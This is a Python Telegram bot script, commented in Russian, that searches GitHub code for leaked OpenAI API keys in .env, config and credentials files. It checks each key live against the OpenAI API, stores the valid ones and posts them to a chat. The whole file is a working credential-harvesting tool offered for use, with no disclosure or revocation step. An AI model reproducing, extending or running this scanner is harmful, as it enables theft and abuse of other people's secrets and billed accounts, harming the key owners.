#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import os
import re
import sys
import fcntl
import asyncio
import sqlite3
import time
import requests
from datetime import datetime, timezone
from concurrent.futures import ThreadPoolExecutor
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import ApplicationBuilder, ContextTypes, CommandHandler, CallbackQueryHandler

# --- ЗАЩИТА ОТ ДУБЛИКАТОВ ---
LOCK_FILE = "/tmp/keyhunt_bot.lock"
try:
    _lock_fd = open(LOCK_FILE, "w")
    fcntl.flock(_lock_fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
    _lock_fd.write(str(os.getpid()))
    _lock_fd.flush()
except BlockingIOError:
    print("❌ Бот уже запущен! Выход...")
    sys.exit(0)
except Exception as e:
    print(f"⚠️ Ошибка лока: {e}")

# --- КОНФИГУРАЦИЯ ---
GH_TOKEN = os.environ.get("GITHUB_TOKEN")
TG_TOKEN = os.environ.get("TG_TOKEN")
DB_PATH = "keyhunt.sqlite3"

# Расширенные паттерны (включая новые форматы 2024-2025)
PATTERNS = [
    ("proj", re.compile(r"\bsk-proj-[A-Za-z0-9_\-]{40,250}")),
    ("legacy", re.compile(r"\bsk-[A-Za-z0-9]{40,64}\b")),
    ("svc", re.compile(r"\bsk-svcacct-[A-Za-z0-9_\-]{40,250}")),
    ("admin", re.compile(r"\bsk-admin-[A-Za-z0-9_\-]{40,250}")),
    ("session", re.compile(r"\bsk-sess-[A-Za-z0-9_\-]{40,250}")),
    ("org", re.compile(r"\bsk-org-[A-Za-z0-9_\-]{40,250}")),
]

# Расширенные запросы (больше вариантов поиска)
QUERIES = [
    '"sk-proj-" in:file',
    '"sk-svcacct-" in:file',
    '"sk-admin-" in:file',
    '"OPENAI_API_KEY=sk-" in:file',
    '"openai_api_key"="sk-" in:file',
    '"openai_api_key": "sk-" in:file',
    'filename:.env "OPENAI_API_KEY"',
    'filename:.env "openai_api_key"',
    'filename:.env.production "OPENAI_API_KEY"',
    'filename:.env.local "OPENAI_API_KEY"',
    'filename:.env.development "OPENAI_API_KEY"',
    'filename:config.json "sk-" "openai"',
    'filename:settings.py "OPENAI_API_KEY"',
    'filename:settings.json "OPENAI_API_KEY"',
    'filename:docker-compose.yml "OPENAI_API_KEY"',
    'filename:.env.example "OPENAI_API_KEY"',
    'filename:credentials.json "sk-"',
    'filename:secrets.json "sk-"',
    'filename:appsettings.json "OpenAI"',
]

PLACEHOLDER = re.compile(r"(xxxx|your|example|placeholder|changeme|abcdef123|test|demo|sample)", re.I)

# --- БАЗА ДАННЫХ ---
def init_db():
    conn = sqlite3.connect(DB_PATH)
    conn.execute("""CREATE TABLE IF NOT EXISTS keys (
        key TEXT PRIMARY KEY, kind TEXT, repo TEXT, path TEXT, url TEXT,
        status TEXT, detail TEXT, found_at TEXT
    )""")
    conn.execute("""CREATE TABLE IF NOT EXISTS checked_keys (
        key TEXT PRIMARY KEY, status TEXT, checked_at TEXT
    )""")
    conn.commit()
    return conn

db = init_db()

# --- КЭШ ПРОВЕРЕННЫХ КЛЮЧЕЙ ---
checked_cache = {}
def load_cache():
    try:
        rows = db.execute("SELECT key, status FROM checked_keys").fetchall()
        for key, status in rows:
            checked_cache[key] = status
    except:
        pass
load_cache()

# --- ПРОВЕРКА КЛЮЧА (с кэшированием) ---
def check_openai_key(key: str):
    if key in checked_cache:
        return checked_cache[key], "Из кэша"
    
    headers = {"Authorization": f"Bearer {key}", "Content-Type": "application/json"}
    try:
        r = requests.get("https://api.openai.com/v1/models", headers=headers, timeout=10)
        if r.status_code == 200:
            status = "VALID"
        elif r.status_code == 401:
            status = "DEAD"
        elif r.status_code == 429:
            status = "VALID"
        else:
            status = "UNKNOWN"
    except Exception as e:
        status = "ERROR"
    
    checked_cache[key] = status
    try:
        db.execute("INSERT OR REPLACE INTO checked_keys VALUES (?,?,?)",
                  (key, status, datetime.now(timezone.utc).isoformat()))
        db.commit()
    except:
        pass
    
    return status, "Проверено"

# --- ПАРАЛЛЕЛЬНОЕ СКАЧИВАНИЕ ФАЙЛОВ ---
executor = ThreadPoolExecutor(max_workers=10)

def download_file(url: str) -> str:
    try:
        r = requests.get(url, timeout=10, headers={"User-Agent": "Mozilla/5.0"})
        if r.status_code == 200:
            return r.text
    except:
        pass
    return ""

async def download_file_async(url: str) -> str:
    loop = asyncio.get_event_loop()
    return await loop.run_in_executor(executor, download_file, url)

# --- ПОИСК СО СТАТИСТИКОЙ ---
async def run_scan(context: ContextTypes.DEFAULT_TYPE, chat_id: int):
    test_headers = {"Authorization": f"token {GH_TOKEN}", "Accept": "application/vnd.github.v3+json"}
    
    await context.bot.send_message(chat_id, "🔍 Запускаю поиск OpenAI ключей...")
    
    total_queries = len(QUERIES)
    stats = {"files": 0, "keys_found": 0, "keys_valid": 0, "keys_dead": 0, "keys_cached": 0}
    valid_keys = []
    
    for i, query in enumerate(QUERIES, 1):
        await context.bot.send_message(chat_id, f"🔄 [{i}/{total_queries}] {query}")
        
        page = 1
        while page <= 3:
            try:
                r = requests.get(
                    "https://api.github.com/search/code",
                    params={"q": query, "per_page": 30, "page": page},
                    headers=test_headers,
                    timeout=15
                )
                
                if r.status_code == 403:
                    reset = int(r.headers.get("X-RateLimit-Reset", 0))
                    wait = max(reset - int(time.time()) + 5, 15)
                    await context.bot.send_message(chat_id, f"⏳ Лимит GitHub. Жду {wait}с...")
                    await asyncio.sleep(wait)
                    continue
                    
                if r.status_code != 200:
                    break
                    
                items = r.json().get("items", [])
                if not items:
                    break
                    
                # Параллельное скачивание файлов
                tasks = []
                for item in items:
                    raw_url = item["html_url"].replace("github.com", "raw.githubusercontent.com").replace("/blob/", "/")
                    tasks.append((item, raw_url))
                
                # Скачиваем по 5 файлов параллельно
                batch_size = 5
                for batch_start in range(0, len(tasks), batch_size):
                    batch = tasks[batch_start:batch_start + batch_size]
                    
                    for item, raw_url in batch:
                        code = await download_file_async(raw_url)
                        if not code:
                            continue
                        
                        stats["files"] += 1
                        
                        for kind, pattern in PATTERNS:
                            for match in pattern.finditer(code):
                                key = match.group(0)
                                if PLACEHOLDER.search(key):
                                    continue
                                
                                stats["keys_found"] += 1
                                
                                # Проверяем через кэш
                                if key in checked_cache:
                                    stats["keys_cached"] += 1
                                    status = checked_cache[key]
                                else:
                                    status, _ = check_openai_key(key)
                                
                                if status == "VALID":
                                    stats["keys_valid"] += 1
                                    valid_keys.append((key, kind, item))
                                    
                                    msg = (
                                        f"✅ <b>РАБОЧИЙ КЛЮЧ [{kind.upper()}]</b>\n\n"
                                        f"<code>{key}</code>\n\n"
                                        f"📂 {item['repository']['full_name']}\n"
                                        f"📄 {item['path']}\n"
                                        f"<a href='{item['html_url']}'>GitHub</a>"
                                    )
                                    await context.bot.send_message(chat_id, msg, parse_mode="HTML")
                                    
                                    db.execute("INSERT OR IGNORE INTO keys VALUES (?,?,?,?,?,?,?,?)",
                                        (key, kind, item['repository']['full_name'], 
                                         item['path'], item['html_url'], status, "ok", 
                                         datetime.now(timezone.utc).isoformat()))
                                    db.commit()
                                else:
                                    stats["keys_dead"] += 1
                    
                    # Пауза между батчами
                    await asyncio.sleep(2)
                
                page += 1
                await asyncio.sleep(6)
                
            except Exception as e:
                await context.bot.send_message(chat_id, f"❌ Ошибка: {e}")
                break
        
        # Промежуточный отчет каждые 5 запросов
        if i % 5 == 0:
            await context.bot.send_message(chat_id, 
                f"📊 Прогресс: {i}/{total_queries} запросов\n"
                f"Файлов: {stats['files']} | Ключей: {stats['keys_found']} | Рабочих: {stats['keys_valid']}")
    
    # Финальная статистика
    report = (
        f"🏁 <b>Поиск завершен!</b>\n\n"
        f"📄 Файлов проверено: {stats['files']}\n"
        f"🔑 Ключей найдено: {stats['keys_found']}\n"
        f"💾 Из кэша: {stats['keys_cached']}\n"
        f"✅ Рабочих: {stats['keys_valid']}\n"
        f"❌ Мертвых: {stats['keys_dead']}"
    )
    await context.bot.send_message(chat_id, report, parse_mode="HTML")

# --- ОБРАБОТЧИКИ ---
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    keyboard = [[InlineKeyboardButton("🔍 Запустить поиск", callback_data="scan")]]
    await update.message.reply_text(
        "🤖 <b>KeyHunt Bot</b>\nНажми кнопку для поиска рабочих OpenAI ключей:", 
        reply_markup=InlineKeyboardMarkup(keyboard), 
        parse_mode="HTML"
    )

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    if query.data == "scan":
        chat_id = query.message.chat_id
        context.application.create_task(run_scan(context, chat_id))

# --- ЗАПУСК ---
if __name__ == "__main__":
    if not GH_TOKEN or not TG_TOKEN:
        print("❌ Укажите GITHUB_TOKEN и TG_TOKEN!")
        exit(1)
        
    app = ApplicationBuilder().token(TG_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CallbackQueryHandler(button_handler))
    
    port = int(os.environ.get("PORT", 8080))
    
    try:
        import urllib.request, json
        req = urllib.request.Request("http://169.254.169.254/metadata/v1/services/self")
        req.add_header("Metadata-Flavor", "Google")
        with urllib.request.urlopen(req, timeout=3) as resp:
            meta = json.loads(resp.read())
            domain = meta.get("domains", [])[0].get("domain")
    except Exception:
        domain = os.environ.get("RAILWAY_PUBLIC_DOMAIN")
    
    if not domain:
        print("❌ Домен не найден!")
        exit(1)

    url_path = f"/wh_{TG_TOKEN.split(':')[0]}"
    webhook_url = f"https://{domain}{url_path}"
    
    print(f"🌐 Webhook: {webhook_url}")
    print(f"   Порт: {port} | Путь: {url_path}")
    
    app.run_webhook(
        listen="0.0.0.0",
        port=port,
        url_path=url_path,
        webhook_url=webhook_url,
        drop_pending_updates=True,
        allowed_updates=["message", "callback_query"]
    )
